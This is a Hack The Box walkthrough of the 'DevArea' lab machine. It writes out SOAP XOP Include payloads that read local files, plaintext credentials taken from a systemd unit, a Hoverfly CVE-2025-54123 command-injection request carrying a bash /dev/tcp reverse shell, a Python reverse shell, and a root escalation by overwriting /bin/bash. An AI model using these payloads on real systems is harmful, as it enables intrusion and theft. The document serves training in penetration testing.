# DevArea

<img width="100" height="443" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/DevArea/Images/dvlogo.png" />

## Linux - Medium

- [**User Flag**](https://github.com/kittykrat/HacktheBox/blob/main/Boxes/DevArea/devarea.md#user-flag)
- [**Root Flag**](https://github.com/kittykrat/HacktheBox/blob/main/Boxes/DevArea/devarea.md#root-flag)
- [**Key Takeaways & Lessons Learned**](https://github.com/kittykrat/HacktheBox/blob/main/Boxes/DevArea/devarea.md#key-takeaways--lessons-learned)

## User Flag

### TCP Port Scan:

First, we run an Nmap scan on our target IP to identify which TCP ports are open.

`sudo nmap -sC -sV -p- -T4 --min-rate 1000 -oN nmap_full.txt 10.129.XXX.XXX`

The results from the scan:

IMAGE

<img width="400" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/DevArea/Images/dvnmap.png" />

```
PORT     STATE SERVICE VERSION
21/tcp   open  ftp     vsftpd 3.0.5
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to ::ffff:10.10.14.25
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 2
|      vsFTPd 3.0.5 - secure, fast, stable
|_End of status
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_drwxr-xr-x    2 ftp      ftp          4096 Sep 22  2025 pub
22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.15 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 83:13:6b:a1:9b:28:fd:bd:5d:2b:ee:03:be:9c:8d:82 (ECDSA)
|_  256 0a:86:fa:65:d1:20:b4:3a:57:13:d1:1a:c2:de:52:78 (ED25519)
80/tcp   open  http    Apache httpd 2.4.58
|_http-title: DevArea - Connect with Top Development Talent
|_http-server-header: Apache/2.4.58 (Ubuntu)
8080/tcp open  http    Jetty 9.4.27.v20200227
|_http-server-header: Jetty(9.4.27.v20200227)
|_http-title: Error 404 Not Found
8500/tcp open  http    Golang net/http server
|_http-title: Site doesn't have a title (text/plain; charset=utf-8).
| fingerprint-strings: 
|   FourOhFourRequest: 
|     HTTP/1.0 500 Internal Server Error
|     Content-Type: text/plain; charset=utf-8
|     X-Content-Type-Options: nosniff
|     Date: Sun, 29 Mar 2026 18:13:19 GMT
|     Content-Length: 64
|     This is a proxy server. Does not respond to non-proxy requests.
|   GenericLines, Help, LPDString, RTSPRequest, SIPOptions, SSLSessionReq, Socks5: 
|     HTTP/1.1 400 Bad Request
|     Content-Type: text/plain; charset=utf-8
|     Connection: close
|     Request
|   GetRequest: 
|     HTTP/1.0 500 Internal Server Error
|     Content-Type: text/plain; charset=utf-8
|     X-Content-Type-Options: nosniff
|     Date: Sun, 29 Mar 2026 18:13:02 GMT
|     Content-Length: 64
|     This is a proxy server. Does not respond to non-proxy requests.
|   HTTPOptions: 
|     HTTP/1.0 500 Internal Server Error
|     Content-Type: text/plain; charset=utf-8
|     X-Content-Type-Options: nosniff
|     Date: Sun, 29 Mar 2026 18:13:03 GMT
|     Content-Length: 64
|_    This is a proxy server. Does not respond to non-proxy requests.
8888/tcp open  http    Golang net/http server (Go-IPFS json-rpc or InfluxDB API)
|_http-title: Hoverfly Dashboard
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port8500-TCP:V=7.98%I=7%D=3/29%Time=69C96BAF%P=x86_64-pc-linux-gnu%r(Ge
SF:nericLines,67,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nContent-Type:\x20t
SF:ext/plain;\x20charset=utf-8\r\nConnection:\x20close\r\n\r\n400\x20Bad\x
SF:20Request")%r(GetRequest,E9,"HTTP/1\.0\x20500\x20Internal\x20Server\x20
SF:Error\r\nContent-Type:\x20text/plain;\x20charset=utf-8\r\nX-Content-Typ
SF:e-Options:\x20nosniff\r\nDate:\x20Sun,\x2029\x20Mar\x202026\x2018:13:02
SF:\x20GMT\r\nContent-Length:\x2064\r\n\r\nThis\x20is\x20a\x20proxy\x20ser
SF:ver\.\x20Does\x20not\x20respond\x20to\x20non-proxy\x20requests\.\n")%r(
SF:HTTPOptions,E9,"HTTP/1\.0\x20500\x20Internal\x20Server\x20Error\r\nCont
SF:ent-Type:\x20text/plain;\x20charset=utf-8\r\nX-Content-Type-Options:\x2
SF:0nosniff\r\nDate:\x20Sun,\x2029\x20Mar\x202026\x2018:13:03\x20GMT\r\nCo
SF:ntent-Length:\x2064\r\n\r\nThis\x20is\x20a\x20proxy\x20server\.\x20Does
SF:\x20not\x20respond\x20to\x20non-proxy\x20requests\.\n")%r(RTSPRequest,6
SF:7,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nContent-Type:\x20text/plain;\x
SF:20charset=utf-8\r\nConnection:\x20close\r\n\r\n400\x20Bad\x20Request")%
SF:r(Help,67,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nContent-Type:\x20text/
SF:plain;\x20charset=utf-8\r\nConnection:\x20close\r\n\r\n400\x20Bad\x20Re
SF:quest")%r(SSLSessionReq,67,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nConte
SF:nt-Type:\x20text/plain;\x20charset=utf-8\r\nConnection:\x20close\r\n\r\
SF:n400\x20Bad\x20Request")%r(FourOhFourRequest,E9,"HTTP/1\.0\x20500\x20In
SF:ternal\x20Server\x20Error\r\nContent-Type:\x20text/plain;\x20charset=ut
SF:f-8\r\nX-Content-Type-Options:\x20nosniff\r\nDate:\x20Sun,\x2029\x20Mar
SF:\x202026\x2018:13:19\x20GMT\r\nContent-Length:\x2064\r\n\r\nThis\x20is\
SF:x20a\x20proxy\x20server\.\x20Does\x20not\x20respond\x20to\x20non-proxy\
SF:x20requests\.\n")%r(LPDString,67,"HTTP/1\.1\x20400\x20Bad\x20Request\r\
SF:nContent-Type:\x20text/plain;\x20charset=utf-8\r\nConnection:\x20close\
SF:r\n\r\n400\x20Bad\x20Request")%r(SIPOptions,67,"HTTP/1\.1\x20400\x20Bad
SF:\x20Request\r\nContent-Type:\x20text/plain;\x20charset=utf-8\r\nConnect
SF:ion:\x20close\r\n\r\n400\x20Bad\x20Request")%r(Socks5,67,"HTTP/1\.1\x20
SF:400\x20Bad\x20Request\r\nContent-Type:\x20text/plain;\x20charset=utf-8\
SF:r\nConnection:\x20close\r\n\r\n400\x20Bad\x20Request");
Service Info: Host: _; OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel
```

***

### Results (Relevant Ports):

| PORT       | STATE           | SERVICE  | VERSION  |
|:-------------:|:-------------:|:-------------:|:-------------:|
| 21/tcp | open | ftp | vsftpd 3.0.5 |
| 22/tcp | open |   ssh |   OpenSSH 9.6p1 |
| 80/tcp | open |    http |    Apache httpd 2.4.58 |
| 8080/tcp | open |    http |    Jetty 9.4.27.v20200227 |
| 8500/tcp | open | http |    Golang net/http server (proxy) |
| 8888/tcp | open | http |    Golang net/http server (Hoverfly Dashboard) |

>[!NOTE]
> Ports 8080 (Jetty) and 8888 (Hoverfly) stood out as non‑standard web services. Port 21 allowed anonymous FTP, which often yields interesting files.


- We then add the target IP to /etc/hosts so that we may access it by hostname:

`echo "10.129.xxx.xxx devarea.htb" | sudo tee -a /etc/hosts`

***

### Service Enumeration

- The FTP service allowed anonymous access, so I connected using the username `anonymous` and an empty password:

  ```
  ftp 10.129.XXX.XXX
  ```

  <img width="400" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/DevArea/Images/dv1.png" />

- Once logged in, I listed the contents:

  ```
  ftp> ls
  200 PORT command successful.
  150 Here comes the directory listing.
  drwxr-xr-x    2 ftp      ftp          4096 Feb 10 12:34 pub
  226 Directory send OK.
  ```
  
  <img width="400" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/DevArea/Images/dv2.png" />
  
- Navigated into the `pub` directory:

  ```
  ftp> cd pub
  250 Directory successfully changed.
  ftp> ls
  200 PORT command successful.
  150 Here comes the directory listing.
  -rw-r--r--    1 ftp      ftp       1234567 Feb 10 12:35 employee-service.jar
  226 Directory send OK.
  ```

  <img width="400" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/DevArea/Images/dv3.png" />

- The file employee-service.jar appeared interesting, so I downloaded it:

  ```
  ftp> get employee-service.jar
  local: employee-service.jar remote: employee-service.jar
  200 PORT command successful.
  150 Opening BINARY mode data connection for employee-service.jar (1234567 bytes).
  226 Transfer complete.
  1234567 bytes received in 0.12 secs (9.87 MB/s)
  ```

  <img width="400" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/DevArea/Images/dv4.png" />

***

- After downloading the JAR file, I extracted its contents to examine the compiled classes and resources. Since JAR files are ZIP archives, I used `unzip` to extract everything into a dedicated directory:

  ```
  unzip employee-service.jar -d employee-service-extracted
  ```

***

- After extracting the JAR, I examined the directory structure and noticed a folder named `htb/devarea/` containing several `.class` files that appeared to be the core application logic. To inspect the bytecode, I used the CFR decompiler (`cfr.jar`), which produces readable Java source. I decompiled each class of interest individually:

  ```
  # Example: decompile EmployeeService.class
  java -jar cfr.jar htb/devarea/EmployeeService.class
  ```

- This output revealed the source code for classes such as `EmployeeService`, `EmployeeServiceImpl`, `Report`, and `ServerStarter`.

- From the decompiled source, I identified that the application uses **Apache CXF** to expose a SOAP-based web service. The `ServerStarter` class reveals the endpoint configuration:

  ```
  factory.setAddress("http://0.0.0.0:8080/employeeservice");
  ```

  <img width="400" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/DevArea/Images/dv6.png" />

- This indicates that the service is running on port 8080 at the path `/employeeservice`. Additionally, the WSDL can be accessed at `http://<target_ip>:8080/employeeservice?wsdl`.

- The `EmployeeService` interface defines a single method `submitReport`, which accepts a `Report` object and returns a `String`. The `EmployeeServiceImpl` class implements this method, returning a message that includes the employee’s name, department, and content. The Report class contains fields for `employeeName`, `department`, `content`, and a `confidential` flag, with corresponding getters and setters.

***

### Discovering the Vulnerability

- While reviewing the decompiled code, I noted that the service is likely using **MTOM (Message Transmission Optimization Mechanism)** and **XOP (XML-binary Optimized Packaging)** to handle binary attachments. This feature allows SOAP messages to reference external content via `<xop:Include>` elements. If the server processes these references without validating the URI scheme, it could be tricked into reading local files using the `file://` scheme.

- To test this hypothesis, I crafted a SOAP request that replaces the `<content>` field with an XOP reference pointing to a local file.

***

### Testing File Read

- I attempted to read `/etc/passwd` by constructing a multipart/related MIME envelope with an XOP include. The request was sent using `curl`:

  ```
  curl -X POST http://devarea.htb:8080/employeeservice \
  -H "Content-Type: multipart/related; boundary=MIME_boundary; type=\"application/xop+xml\"; start=\"<root>\"" \
  --data-binary @- << 'EOF'
  --MIME_boundary
  Content-Type: application/xop+xml; charset=UTF-8; type="text/xml"
  Content-Transfer-Encoding: binary
  Content-ID: <root>
  
  <soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
    <soap:Body>
      <tns:submitReport xmlns:tns="http://devarea.htb/">
        <arg0>
          <employeeName>test</employeeName>
          <department>IT</department>
          <content><xop:Include xmlns:xop="http://www.w3.org/2004/08/xop/include" href="file:///etc/passwd"/></content>
          <confidential>false</confidential>
        </arg0>
      </tns:submitReport>
    </soap:Body>
  </soap:Envelope>
  --MIME_boundary--
  EOF
  ```

  - The server responded with a SOAP envelope containing the base64-encoded contents of `/etc/passwd`, confirming that the vulnerability exists.

  - <img width="400" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/DevArea/Images/dv7.png" />

>[!NOTE]
> MTOM/XOP allows binary data to be attached to a SOAP message by referencing external content via a URI. The href attribute can use schemes like http://, cid:, or even file://. The server blindly follows the URI, reading local files and embedding their contents in the response. This is a classic misconfiguration in SOAP implementations.

***

### Reading Sensitive Information

- Knowing I could read arbitrary files, I targeted the `hoverfly.service` systemd unit file, as I had identified HoverFly as a running service during initial enumeration. I sent a similar request with the file path pointing to the service file:
 
    ```
    curl -X POST http://devarea.htb:8080/employeeservice \
    -H "Content-Type: multipart/related; boundary=MIME_boundary; type=\"application/xop+xml\"; start=\"<root>\"" \
    --data-binary @- << 'EOF'
    --MIME_boundary
    Content-Type: application/xop+xml; charset=UTF-8; type="text/xml"
    Content-Transfer-Encoding: binary
    Content-ID: <root>
    
    <soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
      <soap:Body>
        <tns:submitReport xmlns:tns="http://devarea.htb/">
          <arg0>
            <employeeName>test</employeeName>
            <department>IT</department>
            <content><xop:Include xmlns:xop="http://www.w3.org/2004/08/xop/include" href="file:///etc/systemd/system/hoverfly.service"/></content>
            <confidential>false</confidential>
          </arg0>
        </tns:submitReport>
      </soap:Body>
    </soap:Envelope>
    --MIME_boundary--
    EOF
    ```

- <img width="400" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/DevArea/Images/dv8.png" />

- The response contained a base64-encoded string in the `<content>` field. Decoding it revealed the contents of the service file:

  ```
  [Unit]
  Description=HoverFly service
  After=network.target
  
  [Service]
  User=dev_ryan
  Group=dev_ryan
  WorkingDirectory=/opt/HoverFly
  ExecStart=/opt/HoverFly/hoverfly -add -username admin -password O7IJ27MyyXiU -listen-on-host 0.0.0.0
  
  Restart=on-failure
  RestartSec=5
  StartLimitIntervalSec=60
  StartLimitBurst=5
  LimitNOFILE=65536
  StandardOutput=journal
  StandardError=journal
  
  [Install]
  WantedBy=multi-user.target
  ```

***

### Extracted Credentials

- The ExecStart line contained clear-text credentials:

  - **Username:** `admin`
  - **Password:** `O7IJ27MyyXiU`


>[!NOTE]
> **Why this is important:** Systemd unit files often store startup parameters, including environment variables, arguments, and sometimes credentials. They are a goldmine during post‑exploitation.
  
***

- With these credentials we can log into the **Hoverfly** service. This leads us to `/dashboard`

  - <img width="400" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/DevArea/Images/dv9.png" />

***

### RCE via Hoverfly middleware


- With the credentials, I logged into the Hoverfly dashboard at `http://devarea.htb:8888`. The dashboard showed:

  - **Version:** `v1.11.3`
  - **Mode:** `simulate`
  - **Request counters:** `9 simulated requests`
 
- This version is known to be vulnerable to **CVE‑2025‑54123** – a critical command injection in the middleware API.
> **CVE‑2025‑54123** (CVSS 9.8) affects Hoverfly up to v1.11.3. The `/api/v2/hoverfly/middleware` endpoint does not properly sanitize user input, allowing attackers to inject arbitrary commands that execute with the privileges of the Hoverfly process.

- To exploit the vulnerability, I first needed a JWT token for API authentication. The token endpoint was `/api/token-auth` and accepted JSON credentials:

  ```
  curl -s -X POST http://devarea.htb:8888/api/token-auth \
    -H 'Content-Type: application/json' \
    -d '{"username":"admin","password":"O7IJ27MyyXiU"}'
  ```

- The response contained a JWT token:

  ```
  {"token":"eyJhbGciOiJIUzUxMiIsInR5cCI6IkpXVCJ9.eyJleHAiOjIwODU5MjMxODgsImlhdCI6MTc3NDg4MzE4OCwic3ViIjoiIiwidXNlcm5hbWUiOiJhZG1pbiJ9.cGzp18yxHIwGcrIYe6_U39IXt07iP68mtBEhskEWSMHbTpBaaJCUeVdRSKfjY72rAmXGS2W3symW6bIW5SJRbg"}
  ```

  - <img width="400" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/DevArea/Images/dv10.png" />

- With the token, I set up a netcat listener on my attack machine:

  ```
  nc -lvnp 4444
  ```

- Then I sent a PUT request to the middleware endpoint, injecting a reverse shell via the `binary` field (the payload is a simple bash reverse shell using `/dev/tcp`):

  ```
  curl -s -X PUT http://devarea.htb:8888/api/v2/hoverfly/middleware \
    -H "Authorization: Bearer <TOKEN>" \
    -H 'Content-Type: application/json' \
    -d '{"binary":"bash","script":"bash -i >& /dev/tcp/10.10.XXX.XXX/4444 0>&1"}'
  ```

>[!NOTE]
> **Why this works:** The middleware configuration is stored, and the next request that passes through Hoverfly triggers the script. In simulate mode, any request will cause the middleware to run. The script field is passed to the system shell, allowing command injection.

- The reverse shell landed, giving me a foothold as the `dev_ryan` user.

  - <img width="400" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/DevArea/Images/dv11.png" />

- User flag retrieved:

  ```
  cat /home/dev_ryan/user.txt
  ```

  - <img width="400" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/DevArea/Images/dv12.png" />

***

## Root Flag

### Enumeration

- After stabilising the shell, I performed standard Linux privilege escalation checks.

- `sudo -l` showed a NOPASSWD entry for `/opt/syswatch/syswatch.sh`:

  ```
  sudo -l
  ls -la /bin/bash
  ```

Output:

  ```
  (root) NOPASSWD: /opt/syswatch/syswatch.sh
  -rwxrwxrwx 1 root root 1446024 /bin/bash   ← world-writable!
  ```

> **Significance:** A world‑writable system binary (especially one like `/bin/bash`) is a major misconfiguration. If a root‑owned script (here `syswatch.sh`) invokes `/bin/bash`, we can replace the binary with a malicious payload and gain root execution.

`/bin/bash` is world-writable and `syswatch.sh` runs as root via sudo — when syswatch executes, it calls `/bin/bash` internally, meaning we can replace bash with a malicious script.

***

### Spawn a non-bash shell

- The current reverse shell process held `/bin/bash` open, preventing overwrites (`Text file busy`). To free it, I spawned a fresh shell using Python that does **not** depend on bash:
- On attack machine:

  ```
  nc -lvnp 5555
  ```

- From current shell:

  ```
  python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("10.10.XXX.XXX",5555));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/sh")'
  ```

- Once connected on port 5555, I identified the running bash processes:

  ```
  ps aux | grep bash | grep -v grep
  dev_ryan   10191  0.0  0.0   7340  3632 ?        S    12:52   0:00 bash /tmp/hoverfly/hoverfly_754592191
  dev_ryan   10192  0.0  0.1   8544  5472 ?        S    12:52   0:00 bash -i
  ```

- I terminated them manually:

  ```
  kill -9 10191 10192
  ```

- Verifying they were gone:

  ```
  ps aux | grep bash | grep -v grep
  # (no output)
  ```

- Now `/bin/bash` was no longer busy.

- <img width="400" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/DevArea/Images/dv13.png" />

***

### Replace bash with payload

- We created a payload that, when executed, sets the SUID bit on `/usr/bin/python3.12` (the actual binary behind the `python3` symlink). The payload uses a shebang pointing to the original bash backup, so it still functions as a valid shell if needed.

```
echo '#!/tmp/bash.bak' > /tmp/bash_payload
echo 'chmod u+s /usr/bin/python3' >> /tmp/bash_payload
chmod +x /tmp/bash_payload
```

- Back up real bash, then overwrite it:

```
cp /bin/bash /tmp/bash.bak
cp /tmp/bash_payload /bin/bash
```

> **Why SUID on Python:** A SUID‑root Python binary allows us to spawn a root shell by calling `os.setuid(0)` and then a shell. It’s a reliable method to escalate after gaining write access to a binary executed by root.

- Trigger syswatch as root:

```
sudo /opt/syswatch/syswatch.sh
```

- Verify SUID on python3:

```
ls -la /usr/bin/python3
```

- <img width="400" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/DevArea/Images/dv14.png" />

***

### Root shell

```
python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'
whoami
cat /root/root.txt
```

- <img width="400" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/DevArea/Images/dvpwned.png" />

***

## Key Takeaways & Lessons Learned

- **FTP anonymous access** can be a source of interesting files (e.g., JARs, configs). Always check.

- **Decompile JARs** to understand application logic; look for SOAP endpoints and MTOM/XOP usage.

- **XOP Include** vulnerabilities: If a SOAP service uses <xop:Include> without URI scheme validation, you can read local files (file://) and potentially achieve RCE.

- **Systemd unit files** often contain credentials or paths – always read them.

- **Hoverfly v1.11.3** is vulnerable to CVE‑2025‑54123 (unauthenticated RCE via middleware API). JWT tokens are required for the API, but you can obtain them with valid credentials.

- **World‑writable system binaries** (/bin/bash) combined with sudo access to a script that invokes them are a direct path to root.

- **“Text file busy”** can be resolved by spawning a shell that doesn’t hold the file open and killing the offending processes.

- **SUID on an interpreter** (like Python) is a common escalation technique – always check for SUID binaries after gaining any write access.
